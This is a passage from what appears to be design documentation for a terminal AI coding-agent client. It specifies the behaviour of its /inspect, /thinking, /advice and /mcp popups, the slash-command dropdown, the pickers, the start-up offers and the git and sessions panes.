response payload it read back, newest last. It is the view for the question the rendered conversation
cannot answer — the model behaved in a way the transcript does not explain — and the only thing that
settles that is what was said on the connection.

**It opens readable, and `ctrl+r` shows the bytes.** Every captured record carries TWO renderings of
the same payload and the pane picks one per frame. The **readable** one is what it opens on: a request
becomes the single line that says what was asked of the model — `14 messages · 9 tools · model
gpt-oss-20b` — and a response becomes the passages its deltas spell, because a stream that arrived as
three hundred one-token JSON documents is a sentence nobody can read as one. Consecutive deltas of one
kind are ONE passage, hard-wrapped at column 96, its first row carrying `· thinking ` for the model's
private reasoning or `· ` for its reply and every row after it indented two spaces; a tool call is its
own `· tool call <name> <id>` row, named and identified but never argued. `ctrl+r` flips to the **raw**
rendering — the pretty-printed protocol, arguments and all — and flips back. Nothing a payload did not
fit is dropped: a request body that summarises to nothing and any response line that is not a delta
chunk go through in their pretty form in both renderings. Which rendering is showing is the pane's own
state — per pane, in memory, nothing persisted, and a closed pane forgets it — and the hint under the
rows names what the chord would switch **to**: `↑/↓ scroll · ctrl+r raw · esc close` on the readable
side, `↑/↓ scroll · ctrl+r readable · esc close` on the raw one.

**It is armed, and off by default.** The engine captures nothing unless the `ui.inspector` config
key says so, read once at start-up, so a session that never asks for it pays nothing at all. With
nothing captured the pane draws one row rather than an empty box: the key's name where the capture
is off, and "armed — the next model call lands here" where it is on. Those are different answers to
the same silence and only one of them is actionable.

**A bounded ring, oldest first.** The pane holds the twenty most recent halves of a round-trip, each
headed `request · turn 2` — with `· depth 1` on a delegated run's traffic — and its payload under it.
A rendering longer than a hundred lines keeps its head and closes with the same `… (+N more lines)`
every other elided block carries, so the cut is stated rather than made silently; the cap is taken on
**each** rendering separately, with its own dropped count, because the readable and the raw one are
different lengths of the same traffic. Payload rows are **flat**: a line wider than the pane is
clipped at the border like any other unwrapped row, because a wrapped one long enough to outgrow the
whole window would seat nothing at all, and a wire view that goes blank on a big request body is
worse than one that cuts a long line short. The readable rendering is the one that reaches the pane
already broken to width — it carries prose rather than protocol, so it is wrapped once when the
record is captured rather than at the pane, and its rows are flat like every other row here.

**It opens on the newest record.** The rows are a log's order, so the record worth reading is the
last one; the pane opens on the last full window and **follows** it — records arriving while the pane
is up are shown rather than landing below a frozen window, which is the transcript's own behaviour on a
smaller list — and the keys move from there: scrolling up off the end detaches the pane and holds its
window still, and scrolling back down onto the last full window puts it back on the tail. Its keyboard is the
`/usage` report's plus one of its own — `esc`, `↑`/`↓` by a row, `PgUp`/`PgDn` by a window, `ctrl+r`
to flip the rendering, and nothing else — and it is non-modal on the same terms: the box behind it
stays live and every other key goes where it always went, a printable one included, because `ctrl+r`
is a chord and not a character. Its verb is safe while the agent works, which is when the traffic
worth reading is being made.

**It shows the run you are reading.** With a **run view** open the pane is that delegation's own wire
stream and nothing else — the records stamped with the viewed run's run id, which a sibling sharing
its spawning call id never carries — and the
box says which: the title reads `raw wire traffic · repo-scout` rather than the bare name. At the top
level it is the whole ring as it was recorded. There is no key for the scope and no manual filter: a
fan-out braids several runs into one arrival-ordered ring, a reader who opened a child is asking about
that child, and closing the view is what widens it back. Where the ring holds nothing of the viewed
run's stream the pane draws one row naming every cause it covers — `no records for this run — not
called yet, rotated out of the ring, or an unrouted delegation speaking over its parent's connection;
close the view for the whole ring` — rather than the armed row, and never by quietly falling back to
the whole ring. Capture being off keeps its own row even there: that one is actionable, and it is the
cause.

**The pointer works on it exactly as it does on the report.** A click **outside** the box dismisses
the pane and still lands where it was aimed, a click **inside** does nothing and is swallowed rather
than dragging a selection across the transcript drawn under it, and the **wheel** scrolls the record
list one row per notch, clamped at the first row and the last full window — the two ends the keys
stop at — and it detaches and re-attaches the follow at those ends exactly as they do. The `/usage`
report is asked first where both are up, so a click on this pane dismisses the
report above it and is then swallowed here; the `/thinking` pane is asked after this one.

---

## The `/thinking` popup

**What it shows.** `/thinking` opens a bordered pane in the same transcript-side slot holding the
model's **thinking** as plain text — the private reasoning it streams beside its answer, one record
per completed turn, newest last. It is the view for the question the transcript cannot answer
because the transcript never carried the thinking at all: what the model was working through while
it decided. Where the `/inspect` pane shows the wire and wears the protocol on its face, this one
shows prose and nothing else — no JSON, no `·` prefixes, no tool-call rows, no elision inside a
record.

**It is always recording, and there is nothing to arm.** No config key gates it: the reasoning is
already crossing the frame on its way to the activity line, and the pane is a second reader of what
is already there. Nothing it keeps is sent back to the model, written into the transcript or saved
with the session — it is a board beside the conversation, emptied at every session boundary
(`/clear`, `/new`, a `/sessions` resume, `/fork`), so a new or resumed session opens with it empty.

**One heading, then the text.** Each record is one turn's thinking under one heading row — `turn 4`
for the main agent, `repo-scout · turn 2` for a delegation, the same name the run view spells — and
under it the model's own paragraphs, wrapped, every continuation row indented two spaces so a wrap
reads as a wrap rather than as a line the model broke itself. A turn still in flight renders at the
**tail**, where its arrival puts it, and carries no in-progress marker: the text growing is the
marker. With nothing recorded in scope the pane draws one row — `no thinking recorded yet` — rather
than an empty box.

**The rows are wrapped to the pane's own width, not to a fixed column.** Popup rows are truncated at
the border and never re-wrapped, and this pane has no second rendering to recover a cut line from, so
the wrap column is taken from the width the pane is actually drawn at: its inner width less the two
cells every row's marker leads with and the two the scroll bar takes — its own column and the blank
one before it — reserved whether or not the bar is drawn so the text does not re-flow the moment the
list overflows. A resize recomposes the rows and
the scroll offset lands where the same clamp every report applies puts it — or, while the pane is
following its tail, on the last full window of the rows the resize composed. What it holds is bounded
rather than complete — a record keeps its last 64 KB, the board its 64 most recent turns and the
oldest is dropped — because it lives in the frame and not on disk.

**It opens on the newest record**, on the last full window, and **follows** it: the reasoning a turn
streams while the pane is up is shown rather than landing below a frozen window, scrolling up off the
end is what stops that, and scrolling back down onto the last full window is what resumes it. Its
keyboard is the `/usage` report's exactly: `esc`, `↑`/`↓` by a row, `PgUp`/`PgDn` by a window, and nothing else. There is no
`ctrl+r` — one rendering is the point of the pane, and raw bytes are `/inspect`'s job. It is
non-modal on the same terms as the other four reports: the box behind it stays live and every other
key, a printable one included, goes where it always went. The hint under the rows reads `↑/↓ scroll
· esc close`. Its verb is safe while the agent works, which is when the thinking worth reading is
being made.

**It shows the run you are reading.** With a **run view** open the pane holds that delegation's
thinking and nothing else, and the title says which: `thinking — repo-scout` rather than the bare
name. At the top level it is the main agent's own and no child's — a fan-out braids several runs'
reasoning into one arrival-ordered stream, and a reader who has not opened a child is asking about
the agent they are talking to. There is no key for the scope and no manual filter: opening a run is
what narrows it, and closing the view is what widens it back.

**In the give-way order it sits below the `/inspect` pane**, above the `/advice` and `/mcp` panes and the dropdown. It is a window
onto a board that keeps its records whether or not the pane is drawn — reopened on a taller window it
says exactly what it would have said — and of the windows onto retained state, prose a reader
returns to yields before the evidence of a call that has just gone wrong.

**The pointer works on it exactly as it does on the other four reports.** A click **outside** the box
dismisses the pane and still lands where it was aimed, a click **inside** does nothing and is
swallowed rather than dragging a selection across the transcript drawn under it, and the **wheel**
scrolls the rows one per notch, clamped at the first row and the last full window — the two ends the
keys stop at — and it detaches and re-attaches the follow at those ends exactly as they do. It is asked THIRD of the five reports, in the slot's own draw order, so a click aimed
here dismisses the panes above it first; the `/advice` and `/mcp` panes are asked after this one.

---

## The `/advice` popup

**What it shows.** `/advice` opens a bordered pane in the same transcript-side slot holding every
**advise firing** the session's agents handed their model — the text a user `advise:` reaction
injected under its `[advice — …]` fence, trailing a tool result or, for a `session-started` entry,
leading the session's first prompt, and the context-fill notice's rung — one
record per firing, newest last. It is the view for the question the transcript cannot answer because
the transcript never carried the advice at all: what the model was **told** beside the results it
read. The engine's own structural notes — the step notice, the token-budget notice, the time-budget
notice, the delegations ledger, the cancelled cut — are not in it: no reaction fires to write them, so nothing books them,
and `/inspect` is where their bytes are read.

**It is always recording, and there is nothing to arm.** Every firing the engine reports with the
action `advise` or `notice` lands on the board; a Floor guard's retry or intercept does not, because
that is the engine correcting the model rather than advice the model read. Nothing the board keeps is
sent back to the model, written into the transcript or saved with the session — it is a board beside
the conversation, emptied at every session boundary (`/clear`, `/new`, a `/sessions` resume, `/fork`),
so a new or resumed session opens with it empty.

**One heading, then the firings.** Each run of firings from one agent in one turn stands under one
heading row — `turn 4` for the main agent, `repo-scout · turn 2` for a delegation, the very words the
`/thinking` pane spells — and under it each firing opens with one plain row naming what fired,
`context-fill-notice (engine origin) @ post-tool-result` or `style-check (user origin) @
post-tool-result`, followed by the text it carried, wrapped, every continuation row indented two
spaces so a wrap reads as a wrap. The text is what the model saw: for a user reaction the fenced
advice exactly as it was capped for the fence, for the notice the rung it reached (`rung 2 (75%)`).
A firing that carried no text, or only newlines, is its naming row alone; trailing newlines paint
no rows. With nothing recorded the pane draws one row —
`no advice recorded yet` — rather than an empty box.

**The rows are wrapped to the pane's own width**, by the same rule and the same column as the
`/thinking` pane, for the same reason: popup rows are truncated at the border and never re-wrapped,
and this pane has no second rendering to recover a cut line from. What it holds is bounded rather than
complete — the board keeps its 256 most recent firings and the oldest is dropped — because a user
`advise:` fires on every tool call and it lives in the frame and not on disk.

**It shows the whole session.** Unlike `/thinking`, a run view does not narrow it: a delegation's
firings are named by their run in the heading and shown beside the main agent's, because the question
is asked of the session and not of the agent on screen.

**It opens on the newest firing**, on the last full window, and **follows** it exactly as `/thinking`
does: a firing that lands while the pane is up is shown rather than landing below a frozen window,
scrolling up off the end is what stops that, and scrolling back down onto the last full window is
what resumes it. Its keyboard is the `/thinking` pane's exactly: `esc`, `↑`/`↓` by a row,
`PgUp`/`PgDn` by a window, and nothing else — no `ctrl+r`, one rendering. It is non-modal on the same
terms as the other four reports: the box behind it stays live and every other key, a printable one
included, goes where it always went. The hint under the rows reads `↑/↓ scroll · esc close`.

**In the give-way order it sits below the `/thinking` pane**, above the `/mcp` pane and the dropdown: a window onto a
board that keeps its firings whether or not the pane is drawn, and of the windows onto retained state
the one a reader returns to last.

**The pointer works on it exactly as it does on the other four reports.** A click **outside** the
box dismisses the pane and still lands where it was aimed, a click **inside** does nothing and is
swallowed, and the **wheel** scrolls the rows one per notch, clamped at the first row and the last
full window, detaching and re-attaching the follow at those ends as the keys do. It is asked FOURTH of
the five reports, in the slot's own draw order, so a click aimed here dismisses the panes above it
first; the `/mcp` pane is asked after this one.

---

## The `/mcp` popup

**What it shows.** `/mcp` opens a bordered pane in the same transcript-side slot, titled `mcp
servers`, holding one row per configured MCP server under a `server · transport · source · state ·
tools` heading, in the order the servers were first reported. `source` is `global` or `project`
(a server from an adopted Project config); `state` is the phase the server's last lifecycle Event
reported — `dialling`, `connected`, `failed` or `disconnected` — qualified where the bare phase
would mislead: a reconnect that failed while the previous connection still serves reads `failed
(previous connection kept)` and keeps that connection's tool count, and a server closed on purpose
reads `disconnected (denied)` when a `url-safety` edit closed its endpoint; a server whose session
ended on its own — the process exited, the connection dropped — reads `disconnected (lost)` with no
tools. A removed server has no row. Under a failed or lost server's row its cause follows as wrapped
prose, `  cause: …`, rather than as a cell, so a long cause never widens a column of the table. A
lost session is also the one MCP change the transcript notes, in one line: `mcp server <name>
disconnected (lost): <cause>`. With no server configured the pane is one
row, `no MCP servers configured`. Server names, transports and causes are untrusted text, shown with
terminal escapes stripped. A row is faint like every report row, but a failed server's `failed` is
in the error tone the side panel's `mcp` row and the transcript paint a failure in, painted as its
own run beside the row's faint ones so the cells stay plain text (ADR 0111 decision 10, as amended
by `adr-0111-amend-1109c`).

**It reads the MCP fold, never the transcript.** The rows come from the MCP server state every
Driver view folds from `MCPServerEvent`s (ADR 0111 decisions 8 and 9): the composition root emits
one as each server's dial starts and ends and as a live session is closed on purpose or lost, and the
startup state is seeded into the TUI at launch and into each Event journal at its birth. A server
changing state while the pane is up repaints on the next frame. The state belongs to the process,
not the conversation, so `/clear` and a resume leave it alone; while **watching** a session the
fold is the watched process's own, built from its journal's `mcp_server` lines, which is why `/mcp`
is one of the verbs a watch still runs. The pane only reports: reconnecting a failed server stays on
the `/settings` `mcp-servers` row.

**Its keys and pointer are the report's.** `esc`, `↑`/`↓` by a row, `PgUp`/`PgDn` by a window, and
nothing else — no `ctrl+r`, one rendering; the hint reads `↑/↓ scroll · esc close`. It is non-modal
on the same terms as the other four reports, its verb runs while the agent works, and it keeps the
clamp alone rather than following a tail, as `/usage` does: it is a reading, not a stream. A second
`/mcp` on an open pane re-opens it at the top. A click **outside** the box dismisses the pane and
still lands where it was aimed, a click **inside** does nothing and is swallowed, and the **wheel**
scrolls the rows one per notch. It is asked LAST of the five reports, in the slot's own draw order,
so a click aimed here dismisses the panes above it first. **In the give-way order it sits below the
`/advice` pane**, above only the dropdown.

**The side panel's `mcp` section is its glance.** The section lists each server by name with
`state · N tools` right-aligned, shows itself under `auto` while a server is dialling, failed or
disconnected, and a click on it — or `⏎` on it in navigation mode — opens this pane
([`docs/layout/side-panel-layout.md`](docs/layout/side-panel-layout.md)).

---

## The prompt box's mini-language

**One dropdown for `/`.** Typing a `/` token opens ONE suggestion pane above the box — the same
bordered, titled pane the `/sessions` browser and the approval prompt use, in the slot that
shrinks the transcript to make room. It is titled `commands and skills` and it lists both:
commands, prefix-matched, each with its one-line summary; and skills, matched on id and
display name, each row led by the `✦` skill glyph so the two kinds never read alike. `@` opens the
same pane over workspace files. At most eight rows show — and fewer than eight when the window
cannot spare eight, because the dropdown answers to the same row budget every pane does (the
section above): a short terminal scrolls a smaller window around the selected row, and one with no
rows to give counts the whole menu onto the title row rather than opening an empty pane under a
hint still offering `↑/↓ select`. Those eight rows are a block, set off by the house blank under the
title and closed by the one over the hint, and the two go before the eighth row does. The hint line
under the rows reads
`↑/↓ select · ⏎/tab accept · esc dismiss`. The rows rank by **match quality** — an exact name
first, then the names the typed partial starts, then the ones that merely contain it — and rows of
equal quality keep the scan order behind the menu: the commands, alphabetically, and then the
skills in catalog order. A bare `/` therefore still reads alphabetically, because with nothing
typed every name ranks alike and nothing reorders, so the menu can be scanned without knowing the
tables behind it; a typed `imple`, though, puts `/implement-plan` above `/feature-implementation`,
because the row the human is reaching for should not sit under one that merely spells the same
letters somewhere inside. Every verb the parser knows is in it — `/stop-server` and `/unload-model`
included. Those two act on the session's own server and say so in their names, and a verb the human
cannot discover is a verb they will not find.

**One row answers to the bound model: `/effort`.** When the model reports no thinking-effort dial
the menu simply omits that row (ADR 0060), the way the footer omits its effort word — a dial that
does not exist is not a thing to offer setting, and absence is the whole signal, so there is no
greyed-out disabled row. The withholding is presentation only: typed by hand the verb still runs,
and answers by saying the model reports no dial. Bind a model that has one and the row is back.

**A skill row says where the skill came from.** After its id, a skill row carries the source dir it
was loaded from — `✦ /clean-code · workspace` for one the opened project ships in its `skills/` or
`.apogee/skills`, `· claude` and `· copilot` for one from the project's `.claude/skills` or
`.copilot/skills` (the folders Claude Code and GitHub Copilot keep, so a skill written for another
agent says so), `· library` for one from the user's own `~/.apogee/skills`, `· shipped` for one
compiled into apogee, `· elsewhere` for a dir neither root accounts for. It is the
one thing on the row a `SKILL.md` does not write for itself: the id, the display name and the
description are all the project's own text, and a skill that names and describes itself as a command
sorts *above* the verb it imitates. The source sits beside the id rather than after the description
because the description is the untrusted half and it is long — placed after it, a padded description
would push the disclosure off the pane's right edge. The same rule bounds the id itself: it renders
folded onto one line, its whitespace runs collapsed, clipped to 32 runes with a trailing `…`, so a
padded id can never paint as a short innocent token with its payload cut off at the edge. The
`/skills` report labels its loaded rows the same way, from the same renderer.

**Its rows are columns, not sentences.** A dropdown row is not one concatenated string. The name
and its one-line summary render as **vertically aligned columns**, each padded to the widest cell
in it, so every summary in the pane starts at the same screen column however long the verbs and
skill names beside them run — and in the merged `/` menu a skill's description is aligned against
the command summaries above it, so the two kinds read as one table rather than two lists stacked.
The busy-state `— runs at idle` tag is a column of its own after the summary, and it costs the pane
nothing while the engine is idle, because a column no row fills collapses away. `@`'s file rows
have one field and so no columns to align: they render exactly as they always did. The full rule
is the **Column contract** under "One overlay for 'which one?'" below, which governs every pop-up
pane alike — this dropdown, the pickers, and the `/sessions` browser.

**It follows the caret, not the end of the line.** The token being completed is the word the caret
stands in or immediately after — so a draft already in the box does not shut the menu out, and
going back to fix a misspelled skill id mid-message offers exactly the same menu the end of the
buffer does. Accepting splices over that token alone and puts the caret just after the splice;
everything on either side is untouched.

**Accepting a command RUNS it.** The `/verb` is cut out of the draft and the command fires; the
rest of what was typed stays in the box with the caret where it belongs. The verbs that need what
follows them are the exception and complete instead: the ones that take arguments — today
`/color-scheme`, `/confine`, `/rename` and `/schedule` (and arguments are only ever read from a
whole-line invocation). `/model`, `/server` and `/sub-agents-server` take an argument too, but their
bare form is a whole verb — it opens a picker and changes nothing until that picker is accepted — so
accepting their row runs them like any other. Accepting a skill row writes that skill's own `/id ` token into the text.

**One overlay for "which one?".** `/model`, `/server` and `/sub-agents-server` with nothing after
them open a
picker: the same bordered pane as the `/sessions` browser, one row per choice, one highlight,
`type to filter · ↑/↓ select · ⏎ switch · esc close` under it, at most eight rows with a window
scrolling around the selection — set off, like the browser's, by the house blank under the title and
the one over the hint. It is modal — while it is open every key belongs to it but the frame chords, `ctrl+c` and
`ctrl+l`, which keep their frame meaning under every pane. `/server` lists the servers
`config.yaml` names plus the one this session started on, in three columns — `name`, `— endpoint`,
`· current` — and the row the session is on is the one that fills the third, faintly; picking it
says so instead of switching. **The second server-kind question is `/sub-agents-server`**, which
asks something else of the same list: not where this session runs but where its DELEGATIONS run.
Its title says so — `sub-agents server — where delegations run` — and its rows are those same
entries in two columns only, `name` and `— endpoint`, with **one more row under them**: `auto`,
whose second cell reads `— no routing; delegations run on this session's own server`. That row
names no entry — it is an ACTION and not a marker, taking it clears the routing rather than
pointing it somewhere — and it is offered unconditionally, on a file with two entries as on one
with ten. There is deliberately no `· current` cell on any of them: the
mark means "the session is bound here", which is the one thing a delegation target is
not, and it opens on the FIRST row rather than on a marked one, because which entry takes the
delegations right now is the wiring's state and a highlight guessed from the session's own server
would point at the wrong row on every session that routes elsewhere. Taking a row moves where the
delegations spawned from then on go and leaves the session exactly where it is — nothing about this
session switches, so its hint reads `⏎ choose` — and the transcript gets
one line naming the entry, with `· sub-agents-server: saved` after it when the choice was recorded
into the file. The `auto` row's line names no entry, because there is none to name: it says the
word the row carries and what taking it resolved to —
`sub-agents server: auto · this session's own server` — and the clause after it is the opposite
write's, `· sub-agents-server: cleared`,
since accepting that row REMOVES the key rather than writing one. The two clauses are never
interchangeable: claiming "saved" for a removal would send a reader looking in `config.yaml` for a
line that is no longer there. **Both server pickers carry each entry's measured speed** (ADR 0085)
while `server-stats:` is on: one more column, last on `/server` (after `· current`, so a truncation
reaches it before the mark) and third on `/sub-agents-server` — `· ttft 1.8s · 42 tok/s · 2/20
failed`, so a row reads `name — endpoint · ttft 1.8s · 42 tok/s · 2/20 failed`. The figures are
the p50 time to first token, the p50 output rate and the failed share of the last attempts,
cancelled ones not counted, for the model bound on that entry — the session's own model on the
server it is talking to, else the entry's `model:` — or, with no model bound, for the one the
entry last recorded, named first in parentheses: `· (qwen) ttft …`. Under five attempts the cell
reads `· no data`; under five that reported usage the rate reads `— tok/s`. When the pane is too
narrow for every row, the `— endpoint` column goes first (on `/sub-agents-server` the description
stays, as `— description`), then the summary truncates at the right edge; the name never does. With
`server-stats: off` the column is absent and both panes draw exactly the rows above. `/model` has
two offerings and lists whichever one the session's own server can answer from: while it is on a
`servers:` entry that names a llama-launcher config,
the Launch profiles that config defines, in the launcher's own order, in five columns — `name`,
`— backend`, `· 32k`, `(:8080)`, `· running` — where the port shows only for a profile that does
not live where this session is pointed and `· running` marks one that is live right now; on any
other entry, what the server currently advertises, in two columns — `model`, `— 32k` — refreshed in
place if a heartbeat lands underneath it. Either way what
the session is ALREADY on is not among the rows — there is no `· current` mark to pick, because
there is no row that would switch nothing, which is what makes the hint's `⏎ switch` true of every
row. Given an argument (`/model <name>`, `/server <name>`, `/sub-agents-server <name>`) the verb acts
straight away and no pane opens at all. When there is nothing to
pick — no monitor, an unreachable server, nothing advertised yet, nothing but the model already
bound, no `servers:` block, no launcher config where one was named, no profiles in it, only the
profile already loaded — the answer is one honest line in the transcript and no empty pane.

**Typing into that pane narrows it, and never reorders it.** It keeps the one filter contract every
*searchable* list keeps — this picker, the `/sessions` browser below and the `/settings` key list
([`docs/layout/settings-screen-layout.md`](docs/layout/settings-screen-layout.md)) — stated once
here (ADR 0053, 2026-10-14 amendment). **A list you search filters; a question you answer does
not.** Every kind that lists things — models, Launch profiles, servers, delegation targets, effort
levels, modes, cycles, schedules, fork points, git actions, branches — filters; the panes that ask a
question with two or three fixed answers — the workflow-boundary confirm (`stop running workflows?
(y/n)`), the two start-up offers, the adoption pane and the rebase confirm below — do not, like the approval and ask_user menus: every
answer is already on screen, so a typed letter could only hide one. Their legends carry no `type
to filter`; a key that is not one of the pane's own (the confirm's `y`/`n`) does nothing, and a
paste over them is dropped.

In a pane that filters, every printable key — letters, digits, punctuation, the space bar — appends
to the overlay's own filter, and there is no activation key to press first: the pane is modal, so no
letter is a verb inside it and all of them can be the filter's. **A paste is typing**: it lands in
the filter folded onto one line. Nothing is typed or pasted into the prompt box while a pop-up is up,
and the filter never touches the draft standing in it. **A row survives when the filter,
lowercased, appears in what the row *says it is*** — never in its live state. Each kind names its
matched text: a model by its id; a Launch profile by its name and backend; a server or a delegation
target by its name (`auto` included); an effort level, a mode, a cycle or a schedule by its label and
the `—` gloss after it, where it has one; a fork point by its prompt's text, never its ordinal; a
git action by its label and its gloss; a branch by its name. The marks and measured cells
painted beside them — the context window, the port, `· running`, `· current`, `· unavailable`,
`· plan`, the endpoint and the `ttft … tok/s` summary — are never matched: a filter that found rows
by their live state would find different rows from one moment to the next, so `run` no longer finds
a profile by its `· running` mark. Case never matters, nothing is ranked and no matched character is
highlighted: the survivors keep the offering's own order, so no row is ever ranked up out from under
the highlight while the text grows. **The highlight stays on its row** while that row still
matches, else it moves to the first match, and it stays where it is when the filter empties; `↑`/`↓`
walk and wrap over the matches only. `⌫` trims a character, and `esc` closes the pane outright even
mid-filter — one key, one meaning, so the legend's `esc close` is never conditionally wrong; `⌫` is
the filter's only undo. The filter dies with the overlay, so the next `/model` opens on the whole
list again.

**What has been typed rides the title row**, as `switch server · filter: qwen▌`, and only while
there is something in it — never on a line of its own, so no row is taken from the list, the blanks
around the rows stay where they were and nothing moves on the first key. Its presence *is* the fact
that the pane is filtered. The caret shows only where typing reaches the filter. When the title row
is too narrow, the title's tail gives way first, behind a `…`, then the hidden-rows count; the
filter itself stays whole, or — wider than the whole row — shows its caret end behind a leading `…`,
because that end is where the next keystroke lands. **The legend follows the filter's state.**
Empty, it leads with `type to filter`; once text is typed, `type to filter` drops and `⌫ trim`
stands just before `esc close`, every other entry in its place (`↑/↓ select · ⏎ switch · ⌫ trim ·
esc close`). **A filter matching nothing** leaves the pane open, titled, with one faint row that
cannot be selected — `no model matches "zzz"`, in the kind's own noun (`server`, `profile`, `level`,
`mode`, `cycle`, `schedule`, `prompt`, `action`, `branch`) with control characters stripped — no highlight for `⏎` to
take, and the legend down to `⌫ trim · esc close`: a verb with no row to act on is a promise the
pane cannot keep, and `⌫` is the way back to a wider list.

**The same overlay asks `/schedule`'s questions.** `/schedule <prompt>` with no cycle in the line
opens the cycle pane — two columns, `1m`, `— every minute` through `4h`, `— every 4 hours` — and,
once a row is taken, the mode pane in its place, opening on a cleared filter because a cycle's
letters are not a mode's: `plan` and `auto`, each with a `—` gloss of what it
means for an unattended run, and a third `· unavailable` cell on `auto` where this host's
Auto-eligibility ladder has closed it. That row is still offered and still selectable; taking it
prints the reason and leaves the pane open, so `plan` is one keypress away and the prompt need not
be retyped. `/schedule-stop` with more than one schedule live opens a third pane over them — `name`,
`— every 1h`, `· plan`, `· running` — and stops the row that is taken. None of the three switches
anything, so the hint under them reads `⏎ choose` and, for the stop pane, `⏎ stop`. They open while the model is working as well as at
idle, on the one rule stated under **The box never goes dead while the model works** below, and they claim
the keyboard there exactly as they do at idle.

**And the same overlay makes the start-up's offer about a plaintext key.** A `servers:` entry whose
`api-key:` is written out in the config file, on a machine whose own secret store apogee can both
write to and read back from, opens a pane nobody asked for — after the pre-bound ask, and never
beside it: a session with no server is asked that question alone, and this one simply comes back at
the next start-up. One note first, naming the entries and the store; then one pane per entry, titled
`key for <name> — move it into <store>?`, over three rows in two columns — `move it`, `— store it in
<store> and point the entry at it`; `not now`, `— leave the file alone; the offer comes back at the
next start-up`; `never for this entry`, `— record plaintext-key-ok: true and stop asking`. The hint
reads `⏎ choose`, because nothing here switches anything. The pane is **armed before it answers**,
on the one latch the approval and ask prompts share: its `⏎`, and the second click that takes a
row, do nothing until the terminal has answered the drain marker asked from behind the pane's frame
(or the two-second backstop lands), so a `⏎` already in flight when the pane rose — the one that
answered the entry before it, above all — moves no key. `↑`/`↓` and `esc` are live at once. The
pane does not filter — it is a question with three fixed answers, not a list to search, so a typed
letter does nothing and its legend carries no `type to filter`. Every answer prints one line saying what
was done and which file says so — a failed move included, since a key that did not move must never
look like one that did — and the next entry's pane opens where the last one closed. `esc` ends the
round outright: whatever is left is a `not now`, and nothing is written. On a machine with no such
store the pane never opens at all; the notice naming the entries and the manual alternatives goes to
stderr before the alternate screen, with the confinement warnings.

**And one more, about a key that was retired.** A `servers:` entry still spelled with the retired
`sub-agents: true` flag opens the same pane once more, after the key offer has had its turn and
never beside it — and it is one question rather than a round, because the answer is a single root
key naming a single entry, and any further flagged entries are named in the notice rather than
asked about one at a time. The note comes first —
`sub-agents: true is retired on <names> — the sub-agents-server: key names the delegation target
now` — and under it a pane titled `delegate to <name> — move the flag into sub-agents-server:?`
over two rows in two columns: `move it`, `— write sub-agents-server: <name> and drop the retired
flag`; `not now`, `— leave the file alone; the offer comes back at the next start-up`. The hint is
`⏎ choose` again, since nothing here switches anything, and the pane arms exactly as the key offer
does. There is no third row: the flag is dead
weight its owner removes once, so an answer that made the question permanent would preserve a line
nothing reads. Either answer prints one line — the move naming the file it wrote, a failed move
saying so, `not now` saying the offer comes back — and closes the pane for the rest of the session;
`esc` is a `not now` and writes nothing.

**And the last, about what the project proposes.** An Allow rule, an MCP server entry or a reaction
in the Project config (`<Project root>/.apogee/config.yaml`) that no adoption or rejection is
recorded for — or whose pin has moved since — is *proposed*, inert until the human adopts it
(ADR 0096 §4, ADR 0104), and it opens the same pane once more, one pane per entry. It gives way to
everything, the pre-bound ask and both offers above included, and comes up at the first fold that
finds the session idle with nothing else up. Its title names the entry it asks about and, like every
pane's title, is cut to the pane's width, never wrapped; for a server or a reaction a body between
the title and the rows shows what Adoption pins, verbatim, and wraps rather than cuts a value. Its
three rows — `adopt`, `not now` (highlighted when the pane opens), `reject` — arm on the approval
prompt's latch as the offers do, and like them the pane does not filter. The pane is specified in
one place — its note, title, body, re-ask reason, rows, answers, arming and narrow-width behaviour,
with mockups at eighty and fifty columns — in
[`docs/layout/user-questions-layout.md`](docs/layout/user-questions-layout.md) §Adoption pane. The
same entries are listed with their state, and can be adopted later, in `/settings`
([`docs/layout/settings-screen-layout.md`](docs/layout/settings-screen-layout.md)).

**And the same overlay offers the git actions** (ADR 0108). `/git`, or a click on the footer's git
segment, opens the **git actions picker**, titled `git actions — <branch>`, two cells per row —
the action and its `—` gloss — under a `⏎ choose` legend: `fetch`; `pull`, `— fast-forward to
origin/main — never a merge commit`; `push`, never forced, which on a branch with no upstream
pushes to `origin` and sets it as the upstream, and with no `origin` is refused with a note naming
the remotes there are; `sync`, pull then push, stopping at the first failure; `switch branch`; and
`rebase onto upstream`. Pull, sync and rebase act against an upstream, so they are offered only
while the branch has one; the rows are derived from the last read, so a read landing under the open
pane moves them, and an accept re-reads the list it drew. `switch branch` lists the local branches
first — the listing is a git process, so its pane opens when the listing lands, never at the click
— in the **branch picker**, titled `switch branch — from <branch>`, one cell per branch with the one
HEAD is on left out, since a row that switches nothing is not a choice; with no other branch it
notes `git switch: no other local branch to switch to` instead, and a dirty tree refuses the
switch. Both kinds are lists, so both filter. `rebase onto upstream` asks first: the **rebase
confirm**, titled `rebase <branch> onto its upstream?`, two rows — `rebase` and `cancel` — that opens
on `cancel` and arms on the approval prompt's latch, so a `⏎` still in flight from the picker answers
nothing and a stray one once armed runs nothing; it is a question, so it does not filter, and
`cancel` notes `git rebase cancelled — nothing ran`. A dirty tree refuses the rebase, and a rebase
that stops on a conflict is aborted — the branch and the tree as they were — with the note naming
the conflicting files.

**The `/sessions` browser types too, which is why its verbs are chords.** The browser filters
exactly as those panes do — any printable key, and any paste folded onto one line, builds the same
case-insensitive filter, shown on the same title row
(`saved sessions  (this workspace) · filter: mo▌`), with the same selection rule, the same `⌫` trim
and the same `esc` close — and its filter is composed *after* the workspace view, so it narrows
whichever scope the pane is showing. Its matched text is the **title
cell with its qualifiers** — the title, the workspace base the all-workspaces view puts there, a
firing's `· ⟳ <schedule>` tag — and never the age, the message count or the spend beside it. That is
what moved the three letter verbs onto control chords: the hint reads
`type to filter · ↑/↓ select · ⏎ resume · ^r rename · ^d delete · ^a this/all · esc close`, where
`^r` arms the rename buffer, `^d` arms the delete confirm and `^a` toggles this workspace against
all of them. A list in which `d` might delete is a list no name can be typed into, and the store of
saved sessions is exactly the place a human wants to type a name. With a filter set, `type to
filter` drops and `⌫ trim` stands before `esc close`. The delete confirm's `y`/`n` and the whole
rename edit are untouched by any of it: they are modal surfaces inside the modal, and none of their
keys reaches the filter. The filter text stays on the title row while one of them is up — the list
it narrowed is still the list — but without its caret, because the next keystroke lands in the
rename field or answers the confirm; a paste goes into the rename field, and a paste over the
confirm is dropped. Toggling the scope leaves the filter standing — it is what the human is looking
for, and the toggle only changes where they are looking — and re-derives the rows under it. An empty
*workspace* still states itself on its one unselectable note row,
`no sessions in this workspace — press ^a to see all`, and that note wins over a filter; a filter
that matched nothing in a workspace that has sessions gets the picker's zero-match row instead,
